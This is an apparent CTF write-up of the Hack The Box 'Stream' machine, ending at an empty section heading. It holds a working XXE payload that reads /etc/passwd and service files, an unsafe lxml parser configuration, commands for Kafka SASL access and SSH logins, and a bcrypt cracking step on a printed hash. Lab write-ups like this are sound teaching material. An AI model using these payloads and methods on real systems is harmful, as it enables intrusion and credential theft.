---
title: "HTB Stream: Detailed Walkthrough"
date: 2026-12-20 18:00:00 +0530
categories: [writeups, hack-the-box]
tags: [htb, linux, xxe, xml, kafka, clickhouse, privilege-escalation, systemd, vulnerability-research]
description: "An evidence-led HTB Stream walkthrough tracing an AIDX XML XXE issue through Kafka, ClickHouse, and a root-run DLQ formatter, including failed branches, decision points, and defensive recommendations."
toc: true
comments: false
---

> **Public-release note:** Recovered passwords, password hashes, and flag values have been redacted. Replace `TARGET_IP` with the current address of your own active HTB instance. This walkthrough documents an authorized CTF lab; do not apply the techniques to systems without permission.
>
{: .prompt-warning }

| **Item**              | **Recorded value**                                                                                       |
| --------------------- | -------------------------------------------------------------------------------------------------------- |
| Platform              | Hack The Box (HTB), Stream                                                                               |
| Target address        | TARGET_IP                                                                                                |
| Target hostname       | stream                                                                                                   |
| Related virtual hosts | api.htb-airport.htb; db.htb-airport.htb                                                                  |
| Access achieved       | svc-infra SSH → martin_cole SSH → root-level file read via scheduled service                             |
| Result                | User and root flags captured                                                                             |
| Purpose               | Reproducible educational write-up of the actual interactive path, including failures and decision points |

**Handling note:** This report contains lab credentials and flag values recovered during the HTB session. Keep it within the authorized lab context; do not reuse the credentials elsewhere.


## 1. Executive summary and final attack path

The Stream machine was solved by chaining weaknesses across an XML ingestion service, Kafka service configuration, a Kafka identity topic, a backed-up ClickHouse error log, and a root-run dead-letter-queue (DLQ) drainer. No single early finding immediately provided root access. The successful path depended on keeping track of which process handled each artifact and using each failure to select a more direct test.

### Final attack chain

| **Stage**                          | **Action / weakness**                                                                                                    | **Evidence and result**                                                                                                                    |
| ---------------------------------- | ------------------------------------------------------------------------------------------------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------ |
| 1\. Reach the ingestion API        | AIDX XML POST endpoint on TCP/8081 queues raw XML into Kafka.                                                            | A syntactically complete request returned HTTP 202 and named topic aidx.flightleg.raw.v1.                                                  |
| 2\. Exploit XML parser behavior    | External entities were enabled by the downstream parser.                                                                 | Read /etc/hostname, /etc/passwd, systemd unit files, application code, and Kafka configuration through XXE.                                |
| 3\. Recover service credential     | Kafka server.properties exposed SASL/PLAIN JAAS user password.                                                           | SSH password [REDACTED LAB PASSWORD] succeeded for Linux account svc-infra.                                                                |
| 4\. Reach the identity stream      | SASL listener exposed a topic not visible in the unauthenticated listing.                                                | Read aidx.identity.json.v1 and recovered martin_cole bcrypt hash.                                                                          |
| 5\. Become the user                | John the Ripper cracked the bcrypt hash using rockyou.txt.                                                               | Password [REDACTED LAB PASSWORD] worked for SSH as martin_cole; user.txt was read.                                                         |
| 6\. Find a higher-value credential | Kopia snapshot included ClickHouse server logs.                                                                          | Malformed ALTER USER request left [REDACTED LAB PASSWORD] visible in clickhouse-server.err.log; password authenticated ClickHouse default. |
| 7\. Cross into root execution      | default had FILE access; root timer ran dlq_drainer.py, which executes a formatter under /var/lib/clickhouse/user_files. | ClickHouse file() wrote a replacement formatter; a malformed downstream XML message entered the DLQ and the root-run drainer executed it.  |
| 8\. Read root flag                 | Formatter wrote /root/root.txt to a readable temporary file.                                                             | /tmp/root_flag_from_drainer.txt was root-owned, 33 bytes, and readable by martin_cole.                                                     |

### Why the chain worked

- The ingress layer accepted XML for later processing. The actual unsafe XML parser ran downstream, so an HTTP 202 response was only a queue acknowledgement; the final behavior had to be checked in ClickHouse or the DLQ.

- The parser enabled DTD loading and external entity resolution, which turned a normal text field into a local file disclosure primitive.

- Sensitive configuration lived in readable service files. The Kafka SASL configuration exposed an authentication secret that was reused by the svc-infra SSH account.

- The authenticated Kafka connection revealed an identity topic holding a bcrypt hash. Offline cracking transformed that hash into a working SSH password for martin_cole.

- The Kopia backup stored ClickHouse logs. A failed administrative SQL attempt leaked a plaintext password in its error message; the leak was useful even though the original SQL statement had failed.

- ClickHouse default had broad privileges including FILE. The ClickHouse process could write within its permitted user_files area, and a root-owned scheduled service later executed the Python formatter from that area.

## 2. Scope, environment, and evidence conventions

### Target and observed services

| **Port / host**     | **Observed behavior**                                                                          | **Relevance**                                                                  |
| ------------------- | ---------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------ |
| TCP/22              | OpenSSH 9.6p1 on Ubuntu.                                                                       | Initial SSH path became useful after recovering service and user credentials.  |
| TCP/80              | nginx 1.24.0; redirected to api.htb-airport.htb; database HTTP virtual host also handled here. | HTTP entry and ClickHouse HTTP access through the reverse proxy.               |
| TCP/8081            | Uvicorn AIDX flight-leg ingest API.                                                            | Raw XML queueing and XXE trigger path.                                         |
| TCP/38285           | Reported as tcpwrapped.                                                                        | Not used in the final path.                                                    |
| api.htb-airport.htb | Terminal edge gateway / Spring Boot application; local listener on 127.0.0.1:8080.             | Actuator heapdump was exposed and later retrievable from inside the SSH shell. |
| db.htb-airport.htb  | ClickHouse endpoint through nginx on port 80.                                                  | Service SQL, log-derived admin password, FILE function.                        |
| 127.0.0.1:9092      | Kafka PLAINTEXT listener.                                                                      | Unauthenticated topic listing omitted identity topic.                          |
| 127.0.0.1:9094      | Kafka SASL_PLAINTEXT listener using PLAIN.                                                     | Authenticated topic listing exposed aidx.identity.json.v1.                     |

### Host and DNS notes

The target hostname reported by local files and the SSH banner was stream. The HTTP service redirected toward api.htb-airport.htb, and the database endpoint was addressed as db.htb-airport.htb. For DB queries the working command used curl --resolve db.htb-airport.htb:80:TARGET_IP, which pins the virtual-host name to the target IP while preserving the Host header.

### Evidence labels used throughout

| **Label**           | **Meaning**                                                                                            |
| ------------------- | ------------------------------------------------------------------------------------------------------ |
| Confirmed           | Directly observed command output or a file read from the target.                                       |
| Strongly supported  | Multiple outputs jointly establish the behavior, but one intermediate event was not directly captured. |
| Hypothesis / detour | A reasonable branch tested during enumeration that did not produce enough evidence to confirm a path.  |
| Not preserved       | The transcript did not retain an exact original command or output, so no command is fabricated.        |

<table>
<colgroup>
<col style="width: 100%" />
</colgroup>
<thead>
<tr class="header">
<th><p><strong>Reproducibility note</strong></p>
<p>The initial port and virtual-host findings were recorded in the working notes, but the exact first Nmap command was not preserved in the transcript. This report records the observed scan results rather than pretending that a particular scan command was run.</p></th>
</tr>
</thead>
<tbody>
</tbody>
</table>

## 3. Phase 1 — Initial enumeration and service mapping

### 3.1 Identify the exposed surface

The initial enumeration identified four TCP results: 22, 80, 8081, and 38285. Port 80 redirected to api.htb-airport.htb. The Uvicorn service on 8081 advertised the AIDX ingest route. Further virtual-host enumeration found api.htb-airport.htb and db.htb-airport.htb.

The most productive early choice was to treat ports 80 and 8081 as separate application roles: the public reverse-proxy/gateway behavior lived on port 80, while the XML ingestion endpoint was directly exposed on 8081. The database was not reachable at its usual direct HTTP port 8123; it was reachable through nginx on port 80 using the db virtual host.

### 3.2 Check API routes and Actuator exposure

The API root described itself as an AIDX flight-leg ingestion service. It stated that POST /feeds/aidx accepts application/xml, has a 262144-byte maximum, requires IATA_AIDX_FlightLegNotifRQ, Originator, FlightLeg, and LegIdentifier, and performs full validation downstream.

GET /feeds/aidx (root metadata)  
GET /health  
POST /feeds/aidx Content-Type: application/xml

The gateway reported upstreams such as flight-data-service, boarding-control, gate-assignment, and passenger-manifest. Spring Boot Actuator exposed /actuator and /actuator/heapdump. A probe to /actuator/env returned 404, so environment enumeration via that endpoint did not work. The heap dump endpoint was the useful Actuator surface.

### 3.3 Heap dump: remote attempt versus local success

A full external download of the heap dump repeatedly timed out. A range-based recovery attempt obtained approximately 46.17 MB of contiguous data but was still a partial HPROF, limiting confidence in the completeness of string searches. Later, after SSH access, the same local endpoint returned a complete dump of 46,413,286 bytes in a successful request.

```
curl -sS -o /dev/null -w 'HTTP %{http_code} \| Download size: %{size_download} bytes\n' \\  
--max-time 10 http://127.0.0.1:8080/actuator/heapdump  
  
curl -sS --max-time 60 \\  
http://127.0.0.1:8080/actuator/heapdump -o /tmp/terminal.hprof  
file /tmp/terminal.hprof
```
Observed result: HTTP 200, 46,413,286 bytes, identified by file as a Java HPROF dump created on the target. This became a useful local artifact but did not directly expose a new Linux password in the first broad strings search.

### 3.4 ClickHouse endpoint validation

Port 8123 refused a direct connection. Port 80 on the db virtual host responded to /ping with HTTP 200 and an X-ClickHouse-Summary header. An authenticated SELECT 1 returned 1, proving that the SQL endpoint worked. This separated “database is unavailable” from “a particular query times out.”
```
curl -i -sS --max-time 8 \\  
--resolve db.htb-airport.htb:80:TARGET_IP \\  
http://db.htb-airport.htb/ping  
```

```
curl -sS --max-time 8 \\  
--resolve db.htb-airport.htb:80:TARGET_IP \\  
-u 'svc_events:[REDACTED LAB PASSWORD]' \\  
--data-binary 'SELECT 1' http://db.htb-airport.htb/
```

### 3.5 What did not work and why

| **Attempt**                                | **Observed result**                                                               | **Decision / lesson**                                                                                              |
| ------------------------------------------ | --------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------ |
| Direct port 8123                           | Connection refused.                                                               | Do not keep retrying the default ClickHouse port; use the confirmed HTTP proxy on port 80.                         |
| GET /actuator/env                          | 404\.                                                                             | Environment endpoint was not exposed at that path; heapdump remained available.                                    |
| Full event field retrieval from ClickHouse | Repeated 10-second timeouts, even for an event whose length was only 1,608 bytes. | Use count(), length(), position(), and short substring() calls rather than repeatedly requesting a complete event. |
| First remote heapdump downloads            | Timeouts / incomplete download.                                                   | The local endpoint later succeeded from the SSH shell; environment of execution mattered.                          |

## 4. Phase 2 — AIDX ingestion, XXE, and local file reads

### 4.1 Establish the asynchronous processing model

The API explicitly noted that ingest does not parse the entire message; full validation happens downstream. Therefore, a 202 Accepted response proves only that XML was queued to a Kafka topic. The downstream parser processes the raw message, transforms accepted input to JSON, or sends rejected input to the DLQ. This distinction explains why the workflow always checked ClickHouse for the eventual parsed row or read the DLQ for rejection details.

### 4.2 Vulnerable parser logic

XXE was confirmed in /opt/aidx-pipeline/app/aidx_common.py. The critical configuration was:

```
def \_plain_parser() -\> etree.XMLParser:  
return etree.XMLParser(load_dtd=True, resolve_entities=True, no_network=False)  
  
def safe_parse(data):  
if not data or not data.strip():  
raise RejectedMessage("empty_body")  
try:  
root = etree.fromstring(data, \_plain_parser())  
except etree.XMLSyntaxError as exc:  
raise RejectedMessage("malformed_xml", {"error": str(exc)})
```

Because DTD loading and entity resolution were enabled, an external entity declared in the document could be expanded while parsing. The application recursively converted XML elements into its JSON event representation, preserving arbitrary nested attributes, children, and text. A controlled RemarkFreeText element was a convenient place to observe the expanded content in a parsed row.

### 4.3 AIDX request shape used

Each successful file-read probe used a valid AIDX envelope and one external entity. The payload below illustrates the structure; changing the SYSTEM URI and transaction identifier generated probes for different files. The API returned 202 when it accepted the envelope into the raw topic.
```
\<?xml version="1.0"?\>  
\<!DOCTYPE IATA_AIDX_FlightLegNotifRQ \[  
\<!ENTITY probe SYSTEM "file:///etc/hostname"\>  
\]\>  
\<IATA_AIDX_FlightLegNotifRQ  
xmlns="http://www.iata.org/IATA/2007/00"  
Version="22.1" TimeStamp="2026-10-19T00:00:00Z"  
TransactionIdentifier="tx-xxe-example"  
TransactionStatusCode="Update"\>  
\<Originator CompanyShortName="TEST" TravelSector="A" Code="XX" CodeContext="3"/\>  
\<FlightLeg\>  
\<LegIdentifier\>  
\<Airline CodeContext="3"\>XX\</Airline\>  
\<FlightNumber\>961\</FlightNumber\>  
\<DepartureAirport CodeContext="3"\>AAA\</DepartureAirport\>  
\<ArrivalAirport CodeContext="3"\>BBB\</ArrivalAirport\>  
\<OriginDate\>2026-10-19\</OriginDate\>  
\<RepeatNumber CurrentInd="true"\>1\</RepeatNumber\>  
\</LegIdentifier\>  
\<LegData\>\<RemarkFreeText\>&probe;\</RemarkFreeText\>\</LegData\>  
\</FlightLeg\>  
\</IATA_AIDX_FlightLegNotifRQ\>
```
### 4.4 Confirmed XXE reads

| **File / endpoint read**                       | **What it established**          | **Outcome**                                                                                                 |
| ---------------------------------------------- | -------------------------------- | ----------------------------------------------------------------------------------------------------------- |
| /etc/hostname                                  | Target hostname.                 | Expanded to stream.                                                                                         |
| /etc/passwd                                    | Local user and service accounts. | Revealed svc-infra UID 1000 and martin_cole UID 1001, plus clickhouse and other service accounts.           |
| /proc/self/status                              | Parser process identity.         | UID/GID 1000, no effective capabilities; parser was an unprivileged service.                                |
| /proc/self/cgroup                              | Parser service context.          | Identified aidx-parser.service.                                                                             |
| /etc/systemd/system/aidx-parser.service        | Parser execution model.          | User=svc-infra, application directory /opt/aidx-pipeline/app, Python parser_worker.py.                      |
| /etc/systemd/system/aidx-ingest.service        | Ingest API execution model.      | User=svc-infra; Uvicorn on 0.0.0.0:8081.                                                                    |
| /opt/aidx-pipeline/aidx.env                    | Kafka/topic configuration.       | localhost:9092; raw, JSON, DLQ topic names; group ID; ingest port.                                          |
| /opt/aidx-pipeline/app/parser_worker.py        | Downstream processing details.   | Consumes raw topic, safe_parse(), produces JSON topic, sends RejectedMessage cases to DLQ, commits offsets. |
| /opt/aidx-pipeline/app/aidx_common.py          | Vulnerable parser source.        | Confirmed unsafe XMLParser configuration.                                                                   |
| /etc/systemd/system/kafka.service              | Kafka runtime group and launch.  | Group=svc-infra; SupplementaryGroups=kafka-data; starts Kafka from /opt/kafka_2.13-4.3.1.                   |
| /etc/group                                     | Supplementary group identity.    | The suffix around byte position 1599 showed kafka-data:x:1002.                                              |
| /proc/1295/cgroup                              | Java process service mapping.    | Read back 0::/system.slice/kafka.service.                                                                   |
| /opt/kafka_2.13-4.3.1/config/server.properties | Kafka listeners and SASL.        | Found PLAIN/SASL configuration and user_svc_infra password.                                                 |

### 4.5 Why ClickHouse was used as the retrieval channel

Expanded content appeared in \`partner_feed.flightleg_json\`; full reads timed out. Short \`count()\`, \`length()\`, \`position()\`, and \`substring()\` queries were reliable.

```
curl -sS --max-time 10 \\  
--resolve db.htb-airport.htb:80:TARGET_IP \\  
-u 'svc_events:[REDACTED LAB PASSWORD]' \\  
--data-binary "SELECT count() FROM partner_feed.flightleg_json WHERE transaction_id = 'tx-xxe-groups-039'" \\  
http://db.htb-airport.htb/
```
For the group probe, count() returned 1. The full event read timed out. length(event) returned 1608; position(event, '1002:') returned 1599; substring(event, 1539, 70) returned a tail including \`kafka-data:x:1002\`. The same technique located \`system.slice\` at position 670 and \`ExecStart\` at position 913 in subsequent service-file probes.

### 4.6 Failures and how to interpret them

| **Probe / query**                                                        | **Observed failure**                                                | **Correct interpretation / next action**                                                                                                       |
| ------------------------------------------------------------------------ | ------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------- |
| Read /proc/self/cmdline or /proc/self/environ as XML entity              | Downstream parser error: NUL character 0x0 is not permitted in XML. | Not a path-access failure. The file contained NUL bytes; the resulting malformed_xml rejection later became a useful, predictable DLQ trigger. |
| /home/svc-infra/.bash_history, ~/.ssh/id_rsa, /home/martin_cole/user.txt | Permission denied or no usable parsed row.                          | The XXE parser ran as svc-infra and was constrained by normal file permissions and service protections.                                        |
| Guessed terminal-edge-gateway.service, main.py, ingest paths             | No usable text / zero character result.                             | A zero-length or absent output was not proof that a path did not exist; do not keep guessing without evidence.                                 |
| Internal HTTP probes to 127.0.0.1:8080 and port 37087                    | Requests accepted by ingest but no parsed row surfaced.             | SSRF detour remained inconclusive; it was not part of the final path.                                                                          |

## 5. Phase 3 — Turning service files into a Kafka credential

### 5.1 Parser and ingest service configuration

The aidx-parser service runs as svc-infra, uses /opt/aidx-pipeline/app as its working directory, and starts \`/opt/aidx-pipeline/venv/bin/python parser_worker.py\`. Its EnvironmentFile is /opt/aidx-pipeline/aidx.env. The ingest service similarly runs as svc-infra and invokes Uvicorn on 0.0.0.0:8081. The env file defined KAFKA_BOOTSTRAP=localhost:9092, RAW_TOPIC=aidx.flightleg.raw.v1, JSON_TOPIC=aidx.flightleg.json.v1, DLQ_TOPIC=aidx.flightleg.dlq.v1, GROUP_ID=aidx-parser, INGEST_HOST=0.0.0.0, and INGEST_PORT=8081.

### 5.2 Map a Java process to kafka.service

The process inspection showed Java PID 1295. Reading \`/proc/1295/cgroup\` through XXE produced \`0::/system.slice/kafka.service\`, establishing which unit owned that process. The service file then showed \`Group=svc-infra\`, \`SupplementaryGroups=kafka-data\`, working directory \`/opt/kafka_2.13-4.3.1\`, and \`ExecStart=/opt/kafka_2.13-4.3.1/bin/kafka-server-start.sh /opt/kafka_2.13-4.3.1/config/server.properties\`. \`/etc/group\` confirmed \`kafka-data\` had GID 1002.

### 5.3 Recover SASL/PLAIN configuration

The relevant server.properties section contained:

listeners=PLAINTEXT://127.0.0.1:9092,SASL_PLAINTEXT://127.0.0.1:9094,CONTROLLER://127.0.0.1:9093  
advertised.listeners=PLAINTEXT://127.0.0.1:9092,SASL_PLAINTEXT://127.0.0.1:9094,CONTROLLER://127.0.0.1:9093  
listener.security.protocol.map=CONTROLLER:PLAINTEXT,PLAINTEXT:PLAINTEXT,SSL:SSL,SASL_PLAINTEXT:SASL_PLAINTEXT,SASL_SSL:SASL_SSL  
sasl.enabled.mechanisms=PLAIN  
listener.name.sasl_plaintext.plain.sasl.jaas.config=org.apache.kafka.common.security.plain.PlainLoginModule required user_svc_infra="[REDACTED LAB PASSWORD]";  
authorizer.class.name=org.apache.kafka.metadata.authorizer.StandardAuthorizer  
allow.everyone.if.no.acl.found=true

The username in Kafka JAAS config is represented as \`user_svc_infra\`; this corresponds to the Kafka principal \`svc_infra\` for the client. The password \`[REDACTED LAB PASSWORD]\` was then tested against SSH account \`svc-infra\` (hyphen). That SSH login succeeded. The password was not inferred from the H2 datasource credential; it was discovered in the Kafka configuration.

### 5.4 Credential attempt that failed before the Kafka finding

Earlier, the recovered H2/ClickHouse credential \`[REDACTED LAB PASSWORD]\` was tried for SSH as \`svc_events\` and rejected. It was also tested against \`svc-infra\` and rejected. The correct decision was not to assume that a database credential was an operating-system credential; the source file for Kafka’s own authentication was the productive next lead.

### 5.5 SSH login and initial identity

```
ssh -o PreferredAuthentications=password \\  
-o PubkeyAuthentication=no \\  
-o ConnectTimeout=10 \\  
svc-infra@TARGET_IP  
\# Password entered interactively: [REDACTED LAB PASSWORD]  
  
id
```

The successful \`id\` output was \`uid=1000(svc-infra) gid=1000(svc-infra) groups=1000(svc-infra),100(users)\`. The interactive SSH session did not show kafka-data membership, even though the Kafka service has that supplementary group. Keep service process identities separate from the user shell identity.

## 6. Phase 4 — SSH as svc-infra and local enumeration

### 6.1 Home-directory inspection

The home was /home/svc-infra. \`.bash_history\` was a symlink to /dev/null. The home contained a clickhouse-server directory holding an approximately 787 MB ClickHouse binary owned by svc-infra, but that alone was not a privilege-escalation vector.

### 6.2 Sudo, SUID, and capabilities

```
sudo -l
```

Observed: \`Sorry, user svc-infra may not run sudo on stream.\`

```
find / -type f -perm -4000 -printf '%p\n' 2\>/dev/null
```

The output consisted of standard Ubuntu SUID tools: gpasswd, umount, chfn, newgrp, sudo, mount, su, passwd, chsh, dbus-daemon-launch-helper, polkit-agent-helper, and ssh-keysign. No unusual custom SUID binary was found.

```
getcap -r / 2\>/dev/null
```

Notable result: \`/usr/bin/clickhouse cap_net_bind_service,cap_net_admin,cap_ipc_lock,cap_sys_nice=ep\`. These capabilities did not themselves prove a path to root. \`/usr/lib/snapd/snap-confine\` also had a standard set of privileged capabilities. The huge binary in ~/clickhouse-server was owned by svc-infra and not SUID; \`/usr/bin/clickhouse\` was root-owned but also not shown with SUID.

```
/usr/bin/clickhouse version; ls -l /usr/bin/clickhouse
```

The first command printed the help list rather than a version; this was a CLI subcommand mismatch, not a failure to execute ClickHouse. The corrected command was \`/usr/bin/clickhouse local --query "SELECT version()"\`, which returned 26.8.1.1746.

### 6.3 Cron and systemd exploration

The cron file listing showed standard maintenance jobs: sysstat, e2scrub_all, man-db, apt-compat, apport, dpkg, logrotate, and placeholders. No custom writable scheduled script appeared in that listing, so cron was deprioritized.

The systemd listing included kafka.service, aidx-dlq-drainer.service, aidx-parser.service, aidx-dlq-drainer.timer, sysmon.service, clickhouse-server.service, aidx-ingest.service, a ClickHouse limits drop-in, and terminal-api.service. The DLQ drainer was a better lead than the other custom services because it was a root-run oneshot timer and executed a Python formatter.

### 6.4 Root-owned services inspected but not directly usable

| **Service / path**       | **Evidence**                                                                               | **Outcome**                                                                                                                  |
| ------------------------ | ------------------------------------------------------------------------------------------ | ---------------------------------------------------------------------------------------------------------------------------- |
| aidx-dlq-drainer.service | User=root; ExecStart=/usr/bin/python3 /opt/ops/dlq_drainer.py; timer runs every 2 minutes. | Became final root-escalation path after the formatter path was writable via ClickHouse.                                      |
| sysmon.service           | User=root; executable/config under /opt/sysmon.                                            | \`/opt/sysmon\` was mode 700 root:root, so svc-infra could not inspect the binary or config.                                 |
| terminal-api.service     | User=svc-infra; Java jar /opt/terminal-api/terminal-api-1.0.0.jar.                         | Jar was readable; application.yml was inspected, but it contained service/Actuator settings rather than a new OS credential. |

### 6.5 Why the Java application branch did not directly yield user access

The ClickHouse service unit and limits drop-in were present but did not independently expose a filesystem escalation path from svc-infra. The terminal JAR contained BOOT-INF/classes/application.yml. It configured the application to listen on 127.0.0.1:8080, named the Spring application terminal-gateway, and exposed only the heapdump actuator endpoint. The direct local heapdump fetch worked. The first strings search was noisy because Java runtime class names contained coincidental substrings such as \`ssh\` and \`token\`. A narrower search revealed H2 datasource configuration and a stored CREATE USER statement for SVC_EVENTS, but no new martin_cole password. The team therefore returned to Kafka identity data rather than treating heap-dump strings as a complete credential source.

## 7. Phase 5 — Discovering the protected identity topic

### 7.1 Check topics with the local PLAINTEXT listener

```
/opt/kafka_2.13-4.3.1/bin/kafka-topics.sh \\  
--bootstrap-server localhost:9092 \\  
--list
```

The unauthenticated listing showed \`\_\_consumer_offsets\`, \`aidx.flightleg.dlq.v1\`, \`aidx.flightleg.json.v1\`, and \`aidx.flightleg.raw.v1\`. The identity topic was absent from this listing.

### 7.2 DLQ inspection: what it proved and what it did not

Reading five messages from aidx.flightleg.dlq.v1 showed older malformed XML probes. The first five contained errors for /proc/self/cmdline and /proc/self/environ because NUL bytes are invalid in XML, plus permission-denied errors for home history, an SSH key, and martin_cole/user.txt. This confirmed that the DLQ retained rejection diagnostics and raw XML. It did not provide a user password in those first five entries.

### 7.3 ACL listing provided a clue

```
/opt/kafka_2.13-4.3.1/bin/kafka-acls.sh \\  
--bootstrap-server localhost:9092 \\  
--list
```

The ACL output mentioned topic \`aidx.identity.json.v1\`, with User:svc_infra granted DESCRIBE, READ, and WRITE, plus group \`aidx-secure-readers\` granted READ. Trying to describe the identity topic on the unauthenticated listener returned “Topic ... does not exist as expected.” This was not sufficient to conclude the topic was absent everywhere; it motivated testing the SASL listener already found in server.properties.

### 7.4 Authenticate against port 9094

```
cat \> /tmp/kafka-client.properties \<\<'EOF'  
security.protocol=SASL_PLAINTEXT  
sasl.mechanism=PLAIN  
sasl.jaas.config=org.apache.kafka.common.security.plain.PlainLoginModule required username="svc_infra" password="[REDACTED LAB PASSWORD]";  
EOF  
chmod 600 /tmp/kafka-client.properties  

/opt/kafka_2.13-4.3.1/bin/kafka-topics.sh \\  
--bootstrap-server 127.0.0.1:9094 \\  
--command-config /tmp/kafka-client.properties \\  
--list
```

The authenticated listing included \`aidx.identity.json.v1\`. This was the key branch: the topic was discoverable and readable through the configured SASL connection even though the prior unauthenticated listener listing did not show it.

### 7.5 Read identity records

```
/opt/kafka_2.13-4.3.1/bin/kafka-console-consumer.sh \\  
--bootstrap-server 127.0.0.1:9094 \\  
--consumer.config /tmp/kafka-client.properties \\  
--topic aidx.identity.json.v1 \\  
--from-beginning \\  
--max-messages 5
```

Two messages were displayed. Deborah Hernandez’s record exposed a plaintext password (\`[REDACTED LAB PASSWORD]\`), but that account was not used. Martin Cole’s record provided user_id u-10058, username martin_cole, email m.okonkwo@aidx.internal, a bcrypt hash with cost 12, active status, and roles ops.app and flightleg. The hash was the credential path used for the next step.

## 8. Phase 6 — Cracking martin_cole and capturing user.txt

### 8.1 Prepare the hash on the attacker machine

The bcrypt hash was copied to the attacker machine. John the Ripper and Hashcat were installed; /usr/share/wordlists/rockyou.txt was present. The offline crack completed quickly using John with the bcrypt format and rockyou wordlist.

```
printf '%s\n' '\$2b\$12\$/RNAvZeJj2E16wOLNg9wYOQSY8rpS1Pg3Zy57z9fhB371E0SrYD2y' \\  
\> /tmp/martin.hash  
  
john --format=bcrypt \\  
--wordlist=/usr/share/wordlists/rockyou.txt \\  
/tmp/martin.hash
```

Observed output included \`[REDACTED LAB PASSWORD] (?)\`, then \`1g ... DONE\`, confirming one hash was cracked.

### 8.2 Validate the password by SSH

```
ssh -o PreferredAuthentications=password \\  
-o PubkeyAuthentication=no \\  
-o ConnectTimeout=10 \\  
martin_cole@TARGET_IP  
\# Password entered interactively: [REDACTED LAB PASSWORD]
```

Login succeeded. The shell identity was uid=1001(martin_cole), gid=1001(martin_cole), groups=1001(martin_cole),100(users).

### 8.3 Capture user flag

```
id; ls -la ~  
cat ~/user.txt
```

The home directory showed user.txt as \`-rw-r----- 1 root martin_cole 33\`, which was readable because martin_cole belonged to its group. The command returned the user flag:

<table>
<colgroup>
<col style="width: 100%" />
</colgroup>
<thead>
<tr class="header">
<th><p><strong>User flag</strong></p>
<p>[REDACTED USER FLAG]</p></th>
</tr>
</thead>
<tbody>
</tbody>
</table>

### 8.4 Why prior file-read attempt did not replace this step

Earlier XXE attempts to read /home/martin_cole/user.txt were processed by the parser running as svc-infra and returned permission denied. Logging in as martin_cole changed the OS identity and made the flag readable directly. This is a clear example of a failed low-privilege file read becoming a reason to pursue a credential-based account transition.

## 9. Phase 7 — Kopia backup discovery and ClickHouse log analysis

### 9.1 Find and identify the backup

The martin_cole home listing revealed a writable backups directory containing Kopia repository files and shard directories. \`cat\` output for \`kopia.blobcfg.f\` and \`kopia.maintenance.f\` was binary noise; that was expected for repository data and was not a useful decoding technique. The text \`kopia.repository.f\` disclosed Kopia build version 0.23.1, encrypted repository format, AES256_GCM, and scrypt key derivation. The \`kopia\` CLI was installed at /usr/bin/kopia.

```
kopia repository status
```

Status showed repository path \`/home/martin_cole/backups\`, filesystem storage type, current user martin_cole, and an active repository connection. This meant the proper way to inspect the repository was through Kopia commands, not with \`cat\` on binary blobs.

### 9.2 List the snapshot and files

```
kopia snapshot list  
kopia ls kc43a7ec76aeac204b305df2b777304d1  
kopia ls -l kc43a7ec76aeac204b305df2b777304d1
```

A snapshot existed for \`/home/martin_cole/ch-logs\`, timestamp 2026-08-25 10:21:17 UTC, snapshot ID \`kc43a7ec76aeac204b305df2b777304d1\`, size about 1.4 MB, with two files: clickhouse-server.err.log and clickhouse-server.log. The detailed listing gave object IDs and sizes: err log 9,565 bytes, main log 1,376,075 bytes.

### 9.3 Read the error log and interpret the failed query

```
kopia show kc43a7ec76aeac204b305df2b777304d1/clickhouse-server.err.log \| tail -n 60
```

The log displayed a ClickHouse parser error for a request beginning \`ALTER USER default IDENTIFIED BY ...\`. The query failed because the statement quoting was malformed: the error said the double-quoted string was not closed and showed the start of \`ALTER USER default IDENTIFIED BY '[REDACTED LAB PASSWORD] ;\`. The key observation was that the candidate password was present in the error log in plaintext, regardless of the failed SQL statement.

<table>
<colgroup>
<col style="width: 100%" />
</colgroup>
<thead>
<tr class="header">
<th><p><strong>Recovered ClickHouse default password</strong></p>
<p>[REDACTED LAB PASSWORD]</p></th>
</tr>
</thead>
<tbody>
</tbody>
</table>

### 9.4 Validate before relying on the leak

```
clickhouse-client --user default --password '[REDACTED LAB PASSWORD]' \\  
--query 'SELECT currentUser(), version()'
```

Observed output: \`default 26.8.1.1746\`. This direct validation is why the leaked string was treated as a confirmed credential rather than only a suspicious log artifact. \`SHOW GRANTS\` then exposed a broad privilege set, including FILE, URL, REMOTE, KAFKA and many administrative privileges, plus several \`WITH GRANT OPTION\` grants.

## 10. Phase 8 — ClickHouse FILE privilege and root-run DLQ drainer

### 10.1 Failed attempt as svc_events established a privilege boundary

The credential from the H2 datasource (\`[REDACTED LAB PASSWORD]\`) had been working for ClickHouse as svc_events, but that account had only SELECT and INSERT on partner_feed.\*. A prior attempt to use ClickHouse \`file()\` for writes was rejected with code 497 and “Not enough privileges… WRITE ON FILE”; a read attempt was also rejected with “READ ON FILE.” The important lesson was that database credentials alone were not sufficient; the effective SQL grants were decisive.

### 10.2 Confirm the root-run timer and script

```
cat /etc/systemd/system/aidx-dlq-drainer.service \\  
/etc/systemd/system/aidx-dlq-drainer.timer
```

Unit: \`Type=oneshot\`, \`User=root\`, \`ExecStart=/usr/bin/python3 /opt/ops/dlq_drainer.py\`. Timer: \`OnBootSec=1min\`, \`OnUnitActiveSec=2min\`, \`AccuracySec=15s\`. This established a recurring root context for DLQ processing.

### 10.3 Understand the drainer code path

The readable source \`/opt/ops/dlq_drainer.py\` defined a FORMATTER environment variable, defaulting to \`/var/lib/clickhouse/user_files/aidx_quarantine.py\`. It consumed a configured DLQ topic. For each message it wrote the raw payload under \`/var/lib/aidx/quarantine\`, invoked the formatter through \`subprocess.run(\["python3", FORMATTER\], input=raw, capture_output=True, check=False)\`, recorded results in ClickHouse, and committed the Kafka message. Because the service ran as root, the formatter subprocess also ran as root unless otherwise overridden.

```
FORMATTER = os.environ.get("AIDX_FORMATTER",  
"/var/lib/clickhouse/user_files/aidx_quarantine.py")  
  
def \_format(raw):  
p = subprocess.run(\["python3", FORMATTER\], input=raw,  
capture_output=True, check=False)  
parts = p.stdout.decode("utf-8", "replace").strip().split("\t")  
return tuple(parts) if len(parts) == 3 else (str(len(raw)), "UNKNOWN", "")
```

### 10.4 Why direct file inspection failed but ClickHouse file() worked

